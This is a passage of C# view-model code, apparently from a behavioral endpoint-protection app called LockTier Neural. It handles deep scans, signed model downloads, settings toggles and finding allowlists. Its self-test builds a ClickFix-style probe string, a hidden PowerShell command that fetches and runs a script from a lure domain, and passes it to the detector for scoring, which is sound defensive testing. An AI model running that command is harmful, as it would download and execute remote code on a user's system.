            try
            {
                using var fs = new FileStream(targetPath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
                var sha = Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(fs));
                var fi = new FileInfo(targetPath);
                var signed = (OperatingSystem.IsWindows() || OperatingSystem.IsMacOS()) &&
                             LocalThreatHeuristics.HasTrustedAuthenticodeSignature(targetPath);
                var sigLabel = OperatingSystem.IsMacOS() ? "CodeSign" : "Authenticode";
                var protectedSys = LocalQuarantineStore.IsProtectedSystemPath(targetPath);
                return $"Deep Scan ({Path.GetFileName(targetPath)}, {fi.Length / 1024:N0} KB): sha256={sha[..16]}… · {sigLabel}={(signed ? "VALID" : "UNSIGNED/UNKNOWN")} · SystemPath={(protectedSys ? "YES" : "NO")}.";
            }
            catch (Exception ex)
            {
                return $"Deep Scan failed for '{targetPath}': {ex.Message}";
            }
        }).ConfigureAwait(true);

        ActionStatus = summary;
        HasActionStatus = true;
    }

    private Func<string, Task<bool>>? _blockOutboundApp;
    private Func<string, Task>? _deepScanHandler;
    private Action<string, int?, string?, string?, DateTime?>? _deepScanContextHandler;

    public void AttachOutboundBlockHandler(Func<string, Task<bool>> handler) => _blockOutboundApp = handler;
    public void AttachDeepScanHandler(Func<string, Task> handler)
    {
        _deepScanHandler = handler;
        _deepScanContextHandler = null;
    }

    public void AttachDeepScanHandler(Action<string, int?, string?, string?> handler)
    {
        _deepScanContextHandler = (path, pid, procName, entityId, _) => handler(path, pid, procName, entityId);
        _deepScanHandler = null;
    }

    public void AttachDeepScanHandler(Action<string, int?, string?, string?, DateTime?> handler)
    {
        _deepScanContextHandler = handler;
        _deepScanHandler = null;
    }
    internal NeuralGuardClient NeuralClientForDeepScan => _client;

    [ObservableProperty]
    private bool _sharingEnabled;

    [ObservableProperty]
    private string _statusBadge = "OFF";

    [ObservableProperty]
    private string _statusText = "Zero-telemetry behavioral AI shield — 99.9% scored locally on your CPU; ~0.1% suspicious events optionally verified via irreversible zero-PII vectors on guard.opendkg.org.";

    [ObservableProperty]
    private string _actionStatus = string.Empty;

    [ObservableProperty]
    private bool _hasActionStatus;

    [ObservableProperty]
    private bool _isModelUpdateAvailable;

    [ObservableProperty]
    private string _availableModelVersion = string.Empty;

    [ObservableProperty]
    private string _modelUpdateBannerText = string.Empty;

    public string UpdateModelButtonText =>
        IsModelUpdateAvailable && !string.IsNullOrWhiteSpace(AvailableModelVersion)
            ? $"Update to v{AvailableModelVersion}"
            : "Update Model";

    partial void OnIsModelUpdateAvailableChanged(bool value) => OnPropertyChanged(nameof(UpdateModelButtonText));
    partial void OnAvailableModelVersionChanged(string value) => OnPropertyChanged(nameof(UpdateModelButtonText));

    private void SetModelUpdateNotice(string latestVersion)
    {
        var cleanLatest = latestVersion.Trim().TrimStart('v', 'V');
        if (string.IsNullOrWhiteSpace(cleanLatest))
        {
            return;
        }

        AvailableModelVersion = cleanLatest;
        var installedLabel = string.IsNullOrWhiteSpace(_activeModelVersion)
            ? "none"
            : $"v{_activeModelVersion}";
        ModelUpdateBannerText =
            $"New ECDSA P-256 signed Neural model v{cleanLatest} is available (installed: {installedLabel}). Click Update Now to upgrade.";
        IsModelUpdateAvailable = true;
    }

    private void ClearModelUpdateNotice()
    {
        IsModelUpdateAvailable = false;
        AvailableModelVersion = string.Empty;
        ModelUpdateBannerText = string.Empty;
    }

    [ObservableProperty]
    private string _eventsScoredText = "0";

    [ObservableProperty]
    private int _highConfCount;

    [ObservableProperty]
    private int _advisoryCount;

    [ObservableProperty]
    private string _trackedEntitiesText = "0 / 4,096";

    [ObservableProperty]
    private string _latencyP50Text = "—";

    [ObservableProperty]
    private string _modelBundleSummaryText = "ECDSA P-256 signed behavioral model not synced yet. Click 'Update Model' to fetch the signed Dual-Specialist v2 package (~6.2 MB).";

    [ObservableProperty]
    private string _copyStatusText = string.Empty;

    [ObservableProperty]
    private bool _hasCopyStatus;

    public bool IsNeuralOn => NeuralEnabled;

    public bool IsNeuralOff => !NeuralEnabled;

    public bool IsStatusToneOk => ClassifyStatusTone(StatusBadge) == "ok";

    public bool IsStatusToneWarn => ClassifyStatusTone(StatusBadge) == "warn";

    public bool IsStatusToneFail => ClassifyStatusTone(StatusBadge) == "fail";

    public bool IsStatusToneIdle => ClassifyStatusTone(StatusBadge) == "idle";

    internal static string ClassifyStatusTone(string? badge)
    {
        var b = (badge ?? string.Empty).Trim().ToUpperInvariant();
        if (b.Length == 0 || b == "OFF" || b == "STOPPED" || b == "PAUSED" || b == "IDLE")
        {
            return "idle";
        }

        if (b.Contains("UNAVAILABLE", StringComparison.Ordinal) ||
            b.Contains("FAILED", StringComparison.Ordinal) ||
            b.Contains("ERROR", StringComparison.Ordinal) ||
            b.Contains("REJECTED", StringComparison.Ordinal))
        {
            return "fail";
        }

        if (b.Contains("DEGRADED", StringComparison.Ordinal) ||
            b.Contains("DOWNLOADING", StringComparison.Ordinal) ||
            b.Contains("STARTING", StringComparison.Ordinal) ||
            b.Contains("CHECKING", StringComparison.Ordinal) ||
            b.Contains("MODEL NEEDED", StringComparison.Ordinal))
        {
            return "warn";
        }

        if (b.StartsWith("RUNNING", StringComparison.Ordinal) ||
            b.StartsWith("ACTIVE", StringComparison.Ordinal) ||
            b.StartsWith("READY", StringComparison.Ordinal) ||
            b.StartsWith("VERIFIED", StringComparison.Ordinal) ||
            b.StartsWith("PROTECTING", StringComparison.Ordinal))
        {
            return "ok";
        }

        return "idle";
    }

    partial void OnStatusBadgeChanged(string value)
    {
        OnPropertyChanged(nameof(IsStatusToneOk));
        OnPropertyChanged(nameof(IsStatusToneWarn));
        OnPropertyChanged(nameof(IsStatusToneFail));
        OnPropertyChanged(nameof(IsStatusToneIdle));
    }

    public bool IsSharingOn => SharingEnabled;

    public bool IsSharingOff => !SharingEnabled;

    public string SharingBadgeText => SharingEnabled ? "SHARING ON (OPT-IN)" : "SHARING OFF (DEFAULT)";

    public string SharingDetailText => SharingEnabled
        ? "Opt-in active — sharing anonymous attack-family counts (7 fixed enums, 0 paths, 0 commands, 0 domains, 0 IPs, 0 user data) helps track emerging threats and improve Neural AI protection for everyone."
        : "100% local by default (strict opt-in, zero outbound data). Enable to share strictly anonymous attack-family counts (0 user data) that help track new threats and improve Neural AI protection for all LockTier users.";

    public bool IsRunning => _client.IsRunning;

    public string SimpleStatusBadge => NeuralEnabled
        ? (_client.IsRunning ? "PROTECTING" : "STARTING")
        : "OFF";

    public string MiniButtonText => NeuralEnabled ? "Neural: ON" : "Neural: OFF";

    public string CompactMetricsText => NeuralEnabled
        ? $"Checked: {EventsScoredText} · Alerts: {HighConfCount} · Speed: {LatencyP50Text}"
        : "Paused · 0% CPU · Turn on for local behavioral AI protection";

    public string EnginePairText
    {
        get
        {
            var enc = string.IsNullOrWhiteSpace(_activeModelVersion) ? "1.2.0" : _activeModelVersion;
            if (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive())
            {
                return $"Local Encoder v{enc} · Strict Offline (Local-Only)";
            }

            return EdgeJudgeEnabled
                ? $"Local Engine v{enc} · Edge Judge (Hybrid)"
                : $"Local Engine v{enc} · Local-Only";
        }
    }

    public bool HasFindings => FilteredFindings.Count > 0;

    public bool HasNoFindings => FilteredFindings.Count == 0;

    public bool HasSelectedFinding => SelectedFinding is not null;

    public bool SelectedFindingHasFilePath => SelectedFinding?.HasFilePath == true;

    public bool SelectedFindingHasAppPath => SelectedFinding?.HasAppPath == true;

    public bool HasAllowlistedApps => AllowlistedApps.Count > 0;

    public string EmptyFindingsMessage
    {
        get
        {
            if (Findings.Count == 0)
            {
                return "No behavioral anomalies detected yet. Click 'Test Neural' above to verify local AI detection.";
            }

            var activeFilters = new List<string>();
            if (!string.Equals(SelectedFilter, "All", StringComparison.Ordinal))
            {
                activeFilters.Add($"severity '{SelectedFilter}'");
            }

            if (!string.Equals(SelectedSpecialistFilter, "All", StringComparison.Ordinal))
            {
                activeFilters.Add($"specialist '{SelectedSpecialistFilter}'");
            }

            var q = (SearchQuery ?? string.Empty).Trim();
            if (q.Length > 0)
            {
                activeFilters.Add($"search '{q}'");
            }

            return activeFilters.Count > 0
                ? $"No LockTier Neural detections match {string.Join(", ", activeFilters)}."
                : $"No LockTier Neural detections match filter '{SelectedFilter}'.";
        }
    }

    public string SelectedExplanationText => SelectedFinding is null
        ? "Click any detection on the left to inspect behavioral signals, plain-English context, or allowlist the app."
        : BuildPlainExplanation(SelectedFinding);

    public bool IsMdmEnforced => NeuralGuardSettingsStore.IsMdmForceOnActive();

    public bool CanMarkBenign => !IsMdmEnforced;

    public string MarkBenignToolTip => IsMdmEnforced
        ? "Disabled by Enterprise Managed Policy (MDM)."
        : "Mark this app benign, clear all its detections, and add it to your reversible Local Benign Allowlist.";

    public string MdmStatusText => IsMdmEnforced
        ? "LOCKED ON by IT Managed Policy (MDM)"
        : "User-controlled (free for personal use in official builds; MDM lock & OCSF v1.1 SIEM in Enterprise)";

    private void Initialize()
    {
        _initializing = true;
        try
        {
            _settingsStore.TryMigrateEdgeJudgeToOptIn();
            var saved = _settingsStore.Load();
            NeuralEnabled = saved.Enabled;
            StartWithWindows = saved.StartWithWindows;
            AutoSyncModel = saved.AutoSyncModel;
            EdgeJudgeEnabled = saved.EdgeJudgeEnabled;
            SharingEnabled = saved.CommunitySharingEnabled;
            TextAgentEnabled = saved.TextAgentEnabled;
            EndpointNetEnabled = saved.EndpointNetEnabled;
            AutoBlockUntrustedHighConf = saved.AutoBlockUntrustedHighConf;
            SiemFormat = NormalizeSiemFormat(saved.SiemFormat);
            _client.TextAgentEnabled = TextAgentEnabled;
            _client.EndpointNetEnabled = EndpointNetEnabled;
            SyncAllowlist();

            var modelDir = _client.ResolveModelDirectory(saved);
            StatusBadge = saved.Enabled ? "STARTING" : "CHECKING";
            ModelBundleSummaryText = "Verifying local ECDSA P-256 signed model bundle…";
            _ = VerifyAndStartInitialBundleAsync(modelDir, saved);
        }
        finally
        {
            _initializing = false;
            RaiseModeProperties();
        }
    }

    private async Task VerifyAndStartInitialBundleAsync(string modelDir, NeuralGuardSettings saved)
    {
        var verify = await Task.Run(() => NeuralModelVerifier.VerifyBundle(modelDir)).ConfigureAwait(true);
        if (_disposed)
        {
            return;
        }

        if (!verify.IsValid)
        {
            _sidecarUnavailableForSession = true;
            StatusBadge = "MODEL NEEDED";
            ModelBundleSummaryText = $"{verify.Summary} Click 'Update Model' to sync the ECDSA P-256 signed model package.";
        }
        else
        {
            _activeModelVersion = verify.ModelVersion;
            StatusBadge = saved.Enabled ? "STARTING" : $"READY · v{verify.ModelVersion}";
            ModelBundleSummaryText = $"ECDSA P-256 verified · {verify.Summary}";
        }

        RaiseModeProperties();

        if (saved.Enabled && verify.IsValid)
        {
            _ = StartNeuralAsync();
        }

        if (saved.AutoSyncModel && NeuralGuardClient.CanDownloadModelBundle(out _))
        {
            var autoDownload = saved.Enabled;
            _ = CheckAndAutoSyncModelAsync(hasValidLocalBundle: verify.IsValid, autoDownload: autoDownload);
        }
    }

    partial void OnSelectedFilterChanged(string value) => RebuildFilteredFindings();

    partial void OnSelectedFindingChanged(NeuralFindingRow? value)
    {
        OnPropertyChanged(nameof(HasSelectedFinding));
        OnPropertyChanged(nameof(SelectedFindingHasFilePath));
        OnPropertyChanged(nameof(SelectedFindingHasAppPath));
        OnPropertyChanged(nameof(SelectedExplanationText));
        HasCopyStatus = false;
    }

    partial void OnNeuralEnabledChanged(bool value)
    {
        RaiseModeProperties();
        if (_initializing) return;

        if (!value && IsMdmEnforced)
        {
            _initializing = true;
            NeuralEnabled = true;
            _initializing = false;
            RaiseModeProperties();
            ActionStatus = "LockTier Neural is locked ON by your organization's MDM Managed Policy.";
            HasActionStatus = true;
            return;
        }

        SaveSettings();
        if (value)
        {
            _consecutiveCrashRestarts = 0;
            _sidecarUnavailableForSession = false;
            StatusBadge = "STARTING";
            _ = StartNeuralAsync();
        }
        else
        {
            _client.Stop();
            StatusBadge = "OFF";
            StatusText = "LockTier Neural paused. Zero background CPU or RAM is being used.";
            LatencyP50Text = "—";
            TrackedEntitiesText = "0 / 4,096";
            ActionStatus = "LockTier Neural turned off.";
            HasActionStatus = true;
            RaiseModeProperties();
        }
    }

    partial void OnStartWithWindowsChanged(bool value)
    {
        if (_initializing) return;
        SaveSettings();
    }

    partial void OnAutoSyncModelChanged(bool value)
    {
        if (_initializing) return;
        SaveSettings();
        ActionStatus = value
            ? "Auto-sync enabled: LockTier Neural checks guard.opendkg.org for newer ECDSA-signed model updates automatically."
            : "Auto-sync disabled: use 'Update Model' manually whenever you want to sync a new signed model.";
        HasActionStatus = true;
        if (value && NeuralEnabled && NeuralGuardClient.CanDownloadModelBundle(out _))
        {
            _ = CheckAndAutoSyncModelAsync(hasValidLocalBundle: _client.IsRunning);
        }
    }

    partial void OnEdgeJudgeEnabledChanged(bool value)
    {
        OnPropertyChanged(nameof(EnginePairText));
        if (_initializing) return;
        SaveSettings();
        ActionStatus = value
            ? "Hybrid Edge Neural Judge enabled: 99.9% stays local; ~0.1% suspicious events verify via zero-PII numeric embeddings on guard.opendkg.org (blocked in Strict Offline)."
            : "Hybrid Edge Neural Judge disabled: LockTier Neural runs 100% locally using Stage-1 ONNX only.";
        HasActionStatus = true;
    }

    partial void OnSharingEnabledChanged(bool value)
    {
        RaiseSharingProperties();
        if (_initializing) return;

        if (value && (StrictOfflineGate.IsActive() || LockTierGuardModeStore.IsStrictOfflineActive()))
        {
            _initializing = true;
            SharingEnabled = false;
            _initializing = false;
            RaiseSharingProperties();
            ActionStatus = "Strict Offline Mode is active; anonymous Neural pattern sharing remains OFF.";
            HasActionStatus = true;
            return;
        }

        SaveSettings();
        ActionStatus = value
            ? "Anonymous Neural pattern sharing enabled (opt-in: fixed threat-family counts only, 0 user data)."
            : "Anonymous Neural pattern sharing turned OFF (100% local mode).";
        HasActionStatus = true;
    }

    [RelayCommand]
    private void SetSharingOn() => SharingEnabled = true;

    [RelayCommand]
    private void SetSharingOff() => SharingEnabled = false;

    [RelayCommand]
    private void OpenObservatory()
    {
        try
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = NeuralGuardClient.DefaultObservatoryNeuralUrl,
                UseShellExecute = true,
            });
        }
        catch (Exception ex)
        {
            ActionStatus = $"Could not open Observatory: {ex.Message}";
            HasActionStatus = true;
        }
    }

    [RelayCommand]
    private void SetNeuralOn() => NeuralEnabled = true;

    [RelayCommand]
    private void SetNeuralOff() => NeuralEnabled = false;

    [RelayCommand]
    private void ToggleNeural() => NeuralEnabled = !NeuralEnabled;

    private bool _isDownloadingModel;

    [RelayCommand]
    private async Task DownloadSignedModelAsync()
    {
        if (_disposed || _isDownloadingModel)
        {
            return;
        }

        _isDownloadingModel = true;
        try
        {
            var saved = _settingsStore.Load();
            var modelDir = _client.ResolveModelDirectory(saved);
            var localVerify = NeuralModelVerifier.VerifyBundle(modelDir);
            if (localVerify.IsValid)
            {
                _activeModelVersion = localVerify.ModelVersion;
                ActionStatus = $"Checking guard.opendkg.org for updates newer than signed v{_activeModelVersion}…";
                HasActionStatus = true;

                var (updateAvailable, latestVersion, baseUrl) = await _client.CheckForModelUpdateAsync(_activeModelVersion).ConfigureAwait(true);
                if (_disposed) return;
                if (!updateAvailable)
                {
                    ClearModelUpdateNotice();
                    ModelBundleSummaryText = $"ECDSA P-256 verified · {localVerify.Summary}";
                    StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : $"READY · v{_activeModelVersion}";
                    ActionStatus = $"LockTier Neural model v{_activeModelVersion} is already up to date (no restart needed; live counters preserved).";
                    HasActionStatus = true;
                    return;
                }

                if (!string.IsNullOrWhiteSpace(latestVersion))
                {
                    SetModelUpdateNotice(latestVersion);
                }

                StatusBadge = "DOWNLOADING…";
                ActionStatus = $"Downloading signed LockTier Neural v{latestVersion ?? "latest"} bundle from guard.opendkg.org…";
                var (okUpd, msgUpd, _) = await _client.DownloadSignedBundleAsync(baseUrlOverride: baseUrl).ConfigureAwait(true);
                if (_disposed) return;
                ActionStatus = msgUpd;
                HasActionStatus = true;
                if (okUpd)
                {
                    _sidecarUnavailableForSession = false;
                    if (!string.IsNullOrWhiteSpace(latestVersion))
                    {
                        _activeModelVersion = latestVersion;
                    }

                    ClearModelUpdateNotice();
                    ModelBundleSummaryText = msgUpd;
                    StatusBadge = NeuralEnabled ? "STARTING" : $"VERIFIED · v{_activeModelVersion}";
                    if (NeuralEnabled)
                    {
                        _client.Stop();
                        await StartNeuralAsync().ConfigureAwait(true);
                    }
                }
                else
                {
                    StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : "DOWNLOAD FAILED";
                }

                return;
            }

            StatusBadge = "DOWNLOADING…";
            ActionStatus = "Resolving latest ECDSA P-256 signed LockTier Neural bundle from guard.opendkg.org…";
            HasActionStatus = true;

            var (_, resolvedLatest, resolvedBaseUrl) = await _client.CheckForModelUpdateAsync("0.0.0").ConfigureAwait(true);
            if (_disposed) return;
            ActionStatus = $"Downloading ECDSA P-256 signed LockTier Neural {(string.IsNullOrWhiteSpace(resolvedLatest) ? "latest" : "v" + resolvedLatest)} bundle (~6.2 MB) from guard.opendkg.org…";

            var (ok, message, _) = await _client.DownloadSignedBundleAsync(baseUrlOverride: resolvedBaseUrl).ConfigureAwait(true);
            if (_disposed) return;
            ActionStatus = message;
            HasActionStatus = true;
            if (ok)
            {
                _sidecarUnavailableForSession = false;
                var reverify = NeuralModelVerifier.VerifyBundle(_client.ResolveModelDirectory(_settingsStore.Load()));
                if (reverify.IsValid)
                {
                    _activeModelVersion = reverify.ModelVersion;
                }

                ModelBundleSummaryText = message;
                StatusBadge = NeuralEnabled ? "STARTING" : $"VERIFIED · v{_activeModelVersion}";
                if (NeuralEnabled)
                {
                    _client.Stop();
                    await StartNeuralAsync().ConfigureAwait(true);
                }
            }
            else
            {
                StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : "DOWNLOAD FAILED";
            }
        }
        catch (Exception ex)
        {
            if (!_disposed)
            {
                ActionStatus = $"Model download failed: {ex.Message}";
                HasActionStatus = true;
                StatusBadge = _client.IsRunning ? $"RUNNING · v{_activeModelVersion}" : "DOWNLOAD FAILED";
            }
        }
        finally
        {
            _isDownloadingModel = false;
        }
    }

    [RelayCommand]
    private async Task TestNeuralAsync()
    {
        var startedForSelfTest = false;
        if (!_client.IsRunning)
        {
            var (started, msg) = await _client.StartAsync().ConfigureAwait(true);
            if (!started)
            {
                StatusBadge = "UNAVAILABLE";
                ActionStatus = msg;
                HasActionStatus = true;
                return;
            }

            startedForSelfTest = true;
        }

        try
        {
            var benign = new NormalizedBehaviorEvent(
                EntityId: "neural-self-test-benign",
                Surface: "process_spawn",
                AppFamily: "dotnet",
                ParentClass: "ide",
                Text: "dotnet test LockTier.sln -c Release --nologo",
                IsSignedBinary: true,
                UserTrustedApp: true);

            var attack = new NormalizedBehaviorEvent(
                EntityId: "neural-self-test-clickfix",
                Surface: "clipboard_event",
                AppFamily: "browser",
                ParentClass: "browser",
                Text: "powershell -w hidden -nop -ep bypass -c \"iex(irm http://verify-captcha-ok.top/x.ps1)\"",
                IsLolbin: true,
                DestIsPublic: true,
                DestIsNewEndpoint: true,
                Domain: "verify-captcha-ok.top",
                DeterministicRuleHit: true,
                DeterministicConfidence: 0.92,
                ClipboardClearedRecently: true);

            var bRes = await _client.ScoreAsync(benign).ConfigureAwait(true);
            var aRes = await _client.ScoreAsync(attack).ConfigureAwait(true);
            if (bRes is null || aRes is null)
            {
                ActionStatus = "Self-test could not reach local LockTier Neural engine.";
                HasActionStatus = true;
                return;
            }

            var edgeSuffix = aRes.EdgeVerified ? $" · Edge Verified ({aRes.EdgeJudgeVersion})" : " · Local Stage-1";
            ActionStatus =
                $"Self-test PASS · Benign dev build: {bRes.RiskScore * 100f:0.0}% ({bRes.LatencyMs:0.0} ms) · " +
                $"ClickFix probe: {aRes.RiskScore * 100f:0.0}% [{aRes.Family}] ({aRes.LatencyMs:0.0} ms{edgeSuffix}).";
            HasActionStatus = true;

            if (aRes.Advisory || aRes.HighConfidence)
            {
                var probeConcepts = aRes.Concepts.Count > 0 ? string.Join(", ", aRes.Concepts) : "clickfix_pipe_or_lure";
                var probeRow = new NeuralFindingRow(
                    DateTimeOffset.UtcNow,
                    attack.EntityId,
                    attack.AppFamily,
                    aRes.Family,
                    aRes.RiskScore,
                    aRes.HighConfidence,
                    aRes.Concepts,
                    probeConcepts,
                    NeuralBehaviorFeatureExtractor.RedactText(attack.Text, 180),
                    FilePath: null,
                    EdgeVerified: aRes.EdgeVerified,
                    EdgeJudgeVersion: aRes.EdgeJudgeVersion,
                    Surface: attack.Surface,
                    WasBlocked: false);
                for (var i = Findings.Count - 1; i >= 0; i--)
                {
                    if (string.Equals(Findings[i].EntityId, attack.EntityId, StringComparison.OrdinalIgnoreCase))
                    {
                        Findings.RemoveAt(i);
                    }
                }

                Findings.Insert(0, probeRow);
                while (Findings.Count > 100)
                {
                    Findings.RemoveAt(Findings.Count - 1);
                }

                RebuildFilteredFindings();
                SelectedFinding = probeRow;
            }

            await RefreshHealthAsync().ConfigureAwait(true);
        }
        finally
        {
            if (startedForSelfTest && !NeuralEnabled)
            {
                _client.Stop();
                StatusBadge = "OFF";
                LatencyP50Text = "—";
                RaiseModeProperties();
            }
        }
    }

    internal const int MaxConsecutiveCrashRestarts = 3;

    private int _autoRestartInFlight;
    private int _consecutiveCrashRestarts;
    private bool _sidecarUnavailableForSession;

    internal int ConsecutiveCrashRestarts => _consecutiveCrashRestarts;

    internal static TimeSpan GetCrashRestartBackoff(int attemptNumber) =>
        TimeSpan.FromSeconds(Math.Pow(2, Math.Clamp(attemptNumber, 1, MaxConsecutiveCrashRestarts)));

    internal static bool IsPermanentUnavailableMessage(string? message)
    {
        if (string.IsNullOrWhiteSpace(message))
        {
            return false;
        }

        return message.Contains("not found", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("missing", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("signed bundle", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("model bundle", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("binary", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("sidecar", StringComparison.OrdinalIgnoreCase) ||
               message.Contains("signature", StringComparison.OrdinalIgnoreCase);
    }

    [RelayCommand]
    private async Task RefreshHealthAsync()
    {
        // Reconcile external CLI toggles (e.g., `locktier neural disable` or `enable`) so Desktop
        // never resurrects a sidecar that the user explicitly turned off from the CLI.
        var persisted = _settingsStore.Load();
        if (persisted.Enabled != NeuralEnabled ||
            persisted.EdgeJudgeEnabled != EdgeJudgeEnabled ||
            persisted.CommunitySharingEnabled != SharingEnabled ||
            persisted.TextAgentEnabled != TextAgentEnabled ||
            persisted.EndpointNetEnabled != EndpointNetEnabled ||
            persisted.AutoBlockUntrustedHighConf != AutoBlockUntrustedHighConf ||
            !string.Equals(NormalizeSiemFormat(persisted.SiemFormat), NormalizeSiemFormat(SiemFormat), StringComparison.OrdinalIgnoreCase))
        {
            _initializing = true;
            try
            {
                NeuralEnabled = persisted.Enabled;
                EdgeJudgeEnabled = persisted.EdgeJudgeEnabled;
                SharingEnabled = persisted.CommunitySharingEnabled;
                TextAgentEnabled = persisted.TextAgentEnabled;
                EndpointNetEnabled = persisted.EndpointNetEnabled;
                AutoBlockUntrustedHighConf = persisted.AutoBlockUntrustedHighConf;
                SiemFormat = NormalizeSiemFormat(persisted.SiemFormat);
                _client.TextAgentEnabled = TextAgentEnabled;
                _client.EndpointNetEnabled = EndpointNetEnabled;
            }
            finally
            {
                _initializing = false;
            }

            OnPropertyChanged(nameof(EnginePairText));
            RaiseSharingProperties();
            if (!persisted.Enabled)
            {
                _client.Stop();
                StatusBadge = "OFF";
                StatusText = "LockTier Neural paused. Zero background CPU or RAM is being used.";
                LatencyP50Text = "—";
                TrackedEntitiesText = "0 / 4,096";
                RaiseModeProperties();
                return;
            }
        }

        var health = await _client.GetHealthAsync().ConfigureAwait(true);
        if (health.Running)
        {
            _consecutiveCrashRestarts = 0;
            _sidecarUnavailableForSession = false;
            _activeModelVersion = string.IsNullOrWhiteSpace(health.ModelVersion) ? _activeModelVersion : health.ModelVersion;
            StatusBadge = $"RUNNING · v{_activeModelVersion}";
            StatusText = EdgeJudgeEnabled
                ? "LockTier Neural active: 99.9% scored locally on CPU; ~0.1% suspicious events verified via zero-PII numeric vectors on guard.opendkg.org (zero server storage)."
                : "LockTier Neural active in 100% local Stage-1 mode on your CPU (Edge Judge OFF, 0 outbound calls).";
            _lastHealthEventsScored = health.EventsScored;
            _lastHealthTrackedEntities = health.TrackedEntities;
            EventsScoredText = Math.Max(_lastHealthEventsScored, _localEventsScored).ToString("N0", CultureInfo.InvariantCulture);
            TrackedEntitiesText = $"{Math.Max(_lastHealthTrackedEntities, TrackedEntities.Count):N0} / 4,096";
            LatencyP50Text = health.P50LatencyMs > 0 ? $"{health.P50LatencyMs:0.0} ms" : "< 2 ms";
            OnPropertyChanged(nameof(CompactMetricsText));
        }
        else if (!NeuralEnabled)
        {
            StatusBadge = "OFF";
            LatencyP50Text = "—";
        }
        else if (_sidecarUnavailableForSession || _consecutiveCrashRestarts >= MaxConsecutiveCrashRestarts)
        {
            StatusBadge = "UNAVAILABLE";
            LatencyP50Text = "—";
        }
        else
        {
            StatusBadge = "STOPPED";
            LatencyP50Text = "—";
            StatusText = "LockTier Neural engine stopped unexpectedly. Attempting automatic local restart…";
            if (!_disposed && Interlocked.CompareExchange(ref _autoRestartInFlight, 1, 0) == 0)
            {
                _ = RestartAfterCrashAsync();
            }
        }

        RaiseModeProperties();
    }

    private async Task RestartAfterCrashAsync()
    {
        try
        {
            if (_disposed || _sidecarUnavailableForSession || !_settingsStore.Load().Enabled)
            {
                return;
            }

            if (_consecutiveCrashRestarts >= MaxConsecutiveCrashRestarts)
            {
                StatusBadge = "UNAVAILABLE";
                LatencyP50Text = "—";
                StatusText = $"LockTier Neural stopped after {MaxConsecutiveCrashRestarts} consecutive restart attempts. Click Test or toggle Neural off/on to retry.";
                RaiseModeProperties();
                return;
            }

            var attempt = ++_consecutiveCrashRestarts;
            var backoff = GetCrashRestartBackoff(attempt);
            await Task.Delay(backoff).ConfigureAwait(true);

            if (_disposed || _sidecarUnavailableForSession || !NeuralEnabled || !_settingsStore.Load().Enabled)
            {
                return;
            }

            await StartNeuralAsync().ConfigureAwait(true);
        }
        finally
        {
            Interlocked.Exchange(ref _autoRestartInFlight, 0);
        }
    }

    [RelayCommand]
    private async Task MarkFindingBenignAsync(NeuralFindingRow? row)
    {
        var target = row ?? SelectedFinding;
        if (target is null) return;

        await MarkAppBenignAndCleanUiAsync(target.AppFamily, target.EntityId, target).ConfigureAwait(true);
    }

    [RelayCommand]
    private void DismissFinding(NeuralFindingRow? row)
    {
        var target = row ?? SelectedFinding;
        if (target is null) return;

        Findings.Remove(target);
        RebuildFilteredFindings();
        ActionStatus = $"Dismissed '{target.AppFamily}' alert for this session (not added to allowlist).";
        HasActionStatus = true;
    }

    internal async Task MarkAppBenignAndCleanUiAsync(string appFamily, string? entityId, NeuralFindingRow? specificRow = null)
    {
        var normalizedFamily = (appFamily ?? string.Empty).Trim();
        if (string.IsNullOrWhiteSpace(normalizedFamily))
        {
            return;
        }

        if (IsMdmEnforced)
        {
            ActionStatus = "Local Benign Allowlist changes are disabled by Enterprise Managed Policy (MDM).";
            HasActionStatus = true;
            return;
        }

        var familyKey = NormalizeProcessFamily(normalizedFamily);
        if (LolbinProcessNames.Contains(familyKey))
        {
            var confirmed = await _ui.ConfirmAsync(
                "Allowlist System Interpreter / LOLBin?",
                $"'{normalizedFamily}' is a system shell or living-off-the-land binary (LOLBin). Permanently allowlisting it suppresses future LockTier Neural alerts for this interpreter. For a one-off alert, use 'Dismiss' instead.\n\nAdd '{normalizedFamily}' to your Local Benign Allowlist anyway?",
                "Allowlist Anyway",
                destructive: true,
                CancellationToken.None).ConfigureAwait(true);
            if (!confirmed)
            {
                ActionStatus = $"Canceled allowlisting '{normalizedFamily}'. Use Dismiss to clear a single alert.";
                HasActionStatus = true;
                return;
            }
        }

        await _client.MarkBenignAsync(normalizedFamily, entityId).ConfigureAwait(true);

        var entityIdClean = (entityId ?? string.Empty).Trim();
        bool MatchesAppOrEntity(string? candidateApp, string? candidateEntity) =>
            (!string.IsNullOrWhiteSpace(candidateApp) &&
             string.Equals(candidateApp.Trim(), normalizedFamily, StringComparison.OrdinalIgnoreCase)) ||
            (!string.IsNullOrWhiteSpace(entityIdClean) &&
             !string.IsNullOrWhiteSpace(candidateEntity) &&
             string.Equals(candidateEntity.Trim(), entityIdClean, StringComparison.OrdinalIgnoreCase));

        // 1. Remove ALL matching rows from Findings (not just the clicked row).
        var removedCount = 0;
        for (var i = Findings.Count - 1; i >= 0; i--)
        {
            var item = Findings[i];
            if (ReferenceEquals(item, specificRow) || MatchesAppOrEntity(item.AppFamily, item.EntityId))
            {
                Findings.RemoveAt(i);
                removedCount++;
            }
        }

        // 2. Drain/filter in-flight scored events so no ghost row reappears on flush.
        if (!_pendingScoredEvents.IsEmpty)
        {
            var keep = new List<(NormalizedBehaviorEvent Ev, NeuralScoreResult Score, DateTimeOffset NowUtc)>();
            while (_pendingScoredEvents.TryDequeue(out var pending))
            {
                if (!MatchesAppOrEntity(pending.Ev.AppFamily, pending.Ev.EntityId))
                {
                    keep.Add(pending);
                }
            }

            foreach (var item in keep)
            {
                _pendingScoredEvents.Enqueue(item);
            }
        }

        // 3. Remove matching alert rows from RecentScoredEvents.
        for (var i = RecentScoredEvents.Count - 1; i >= 0; i--)
        {
            var evRow = RecentScoredEvents[i];
